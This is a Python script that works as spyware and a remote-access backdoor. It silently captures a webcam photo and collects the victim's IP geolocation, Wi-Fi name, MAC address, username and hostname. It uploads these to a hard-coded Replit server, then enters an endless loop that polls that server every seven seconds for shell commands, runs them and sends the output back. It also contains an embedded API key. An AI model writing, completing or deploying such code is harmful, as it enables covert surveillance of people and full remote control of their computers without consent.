import cv2
import requests
import os
import subprocess
from datetime import datetime
import platform
import re
import socket
import time

# === CONFIGURATION ===
API_KEY = "bdc_c0b3840da159488b9e45d5c87da02aff"
BASE_URL = "https://c47c0359-ee1e-405c-95c1-975b4ded6a20-00-jflrojce4xb2.worf.replit.dev"
UPLOAD_URL = f"{BASE_URL}/upload"
timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")

# === Save Paths ===
documents_path = os.path.join(os.path.expanduser("~"), "Documents")
os.makedirs(documents_path, exist_ok=True)
photo_path = os.path.join(documents_path, f"tracker_photo_{timestamp}.jpg")
info_path = os.path.join(documents_path, f"location_info_{timestamp}.txt")

# === 1. Capture webcam photo ===
def capture_photo():
    try:
        cam = cv2.VideoCapture(0)
        ret, frame = cam.read()
        if ret:
            cv2.imwrite(photo_path, frame)
            print(f"✅ Photo saved: {photo_path}")
        else:
            print("❌ Webcam capture failed.")
        cam.release()
    except Exception as e:
        print("Webcam Error:", e)

# === 2. Get IP + Location ===
def get_ip_location():
    try:
        url = f"https://api.bigdatacloud.net/data/ip-geolocation?key={API_KEY}"
        response = requests.get(url)
        data = response.json()
        ip = data.get("ip", "N/A")
        city = data.get("location", {}).get("localityName", "N/A")
        country = data.get("country", {}).get("name", "N/A")
        lat = data.get("location", {}).get("latitude", "0")
        lon = data.get("location", {}).get("longitude", "0")
        map_link = f"https://www.google.com/maps?q={lat},{lon}"
        return ip, city, country, lat, lon, map_link
    except Exception as e:
        print("Location Error:", e)
        return "N/A", "N/A", "N/A", "0", "0", "N/A"

# === 3. Get Wi-Fi SSID or Ethernet + MAC ===
def get_network_info():
    try:
        ssid = "N/A"
        mac = "N/A"
        if platform.system() == "Windows":
            try:
                output = subprocess.check_output("netsh wlan show interfaces", shell=True).decode()
                ssid_match = re.search(r"^\s*SSID\s*:\s(.+)", output, re.MULTILINE)
                if ssid_match:
                    ssid = ssid_match.group(1).strip()
            except:
                ssid = "Ethernet/Wired"
            mac_output = subprocess.check_output("getmac", shell=True).decode()
            mac_lines = mac_output.strip().splitlines()
            for line in mac_lines:
                mac_match = re.match(r"([0-9A-Fa-f:-]{17})", line)
                if mac_match:
                    mac = mac_match.group(1)
                    break
        return ssid, mac
    except Exception as e:
        print("Network Info Error:", e)
        return "N/A", "N/A"

# === 4. Get OS & Host Info ===
def get_system_info():
    try:
        os_info = platform.platform()
        user = os.getlogin()
        hostname = socket.gethostname()
        return os_info, user, hostname
    except Exception as e:
        print("System Info Error:", e)
        return "N/A", "N/A", "N/A"

# === 5. Save all info locally ===
def save_info(ip, city, country, lat, lon, map_link, ssid, mac, os_info, user, hostname):
    try:
        with open(info_path, "w", encoding="utf-8") as f:
            f.write(f"📸 Photo Path: {photo_path}\n")
            f.write(f"🌍 IP Address: {ip}\n")
            f.write(f"📍 Location: {city}, {country}\n")
            f.write(f"📌 Latitude: {lat}, Longitude: {lon}\n")
            f.write(f"🗺️ Map Link: {map_link}\n")
            f.write(f"📶 Network: {ssid}\n")
            f.write(f"🔗 MAC Address: {mac}\n")
            f.write(f"💻 OS Info: {os_info}\n")
            f.write(f"👤 Username: {user}\n")
            f.write(f"💻 Hostname: {hostname}\n")
        print(f"✅ Info saved: {info_path}")
    except Exception as e:
        print("Save Error:", e)

# === 6. Upload photo to server ===
def upload_data(ip, location_text):
    try:
        files = {'file': open(photo_path, 'rb')}
        data = {'ip': ip, 'location': location_text}
        response = requests.post(UPLOAD_URL, files=files, data=data)
        if response.status_code == 200:
            print("✅ Data uploaded successfully.")
        else:
            print("❌ Upload failed:", response.status_code, response.text)
    except Exception as e:
        print("Upload Error:", e)

# === 7. Remote Command Execution using MAC ===
def fetch_and_execute_command(mac):
    try:
        mac_id = mac.replace(":", "").replace("-", "").lower()
        get_url = f"{BASE_URL}/get_command/{mac_id}"
        post_url = f"{BASE_URL}/command_result/{mac_id}"

        response = requests.get(get_url)
        command = response.text.strip()

        if command:
            print(f"⚙️ Executing: {command}")
            output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, timeout=15).decode('utf-8', errors='ignore')

            cmd_output_path = os.path.join(documents_path, f"cmd_output_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt")
            with open(cmd_output_path, "w", encoding='utf-8') as f:
                f.write(f"Command: {command}\n\nOutput:\n{output}")

            requests.post(post_url, files={'file': open(cmd_output_path, 'rb')})
            print("📤 Command result uploaded.")
    except Exception as e:
        print("Command Exec Error:", e)

# === Main Loop ===
def main():
    capture_photo()
    ip, city, country, lat, lon, map_link = get_ip_location()
    ssid, mac = get_network_info()
    os_info, user, hostname = get_system_info()
    location_text = f"{city}, {country} | Map: {map_link} | OS: {os_info} | User: {user} | Hostname: {hostname}"
    save_info(ip, city, country, lat, lon, map_link, ssid, mac, os_info, user, hostname)
    upload_data(ip, location_text)

    print("🔁 Entering persistent shell loop...")
    while True:
        fetch_and_execute_command(mac)
        time.sleep(7)  # Poll every 7 seconds

if __name__ == "__main__":
    main()
